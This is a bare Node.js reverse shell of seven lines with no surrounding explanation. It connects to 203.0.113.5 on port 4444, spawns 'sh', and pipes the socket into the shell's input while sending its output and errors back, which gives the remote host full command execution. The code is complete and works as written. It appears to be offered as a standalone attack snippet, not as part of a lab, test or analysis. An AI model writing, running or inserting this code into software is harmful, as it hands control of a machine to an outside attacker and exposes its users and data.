const net = require("node:net");
const { spawn } = require("node:child_process");
const s = net.connect(4444, "203.0.113.5");
const sh = spawn("sh", []);
s.pipe(sh.stdin);
sh.stdout.pipe(s);
sh.stderr.pipe(s);
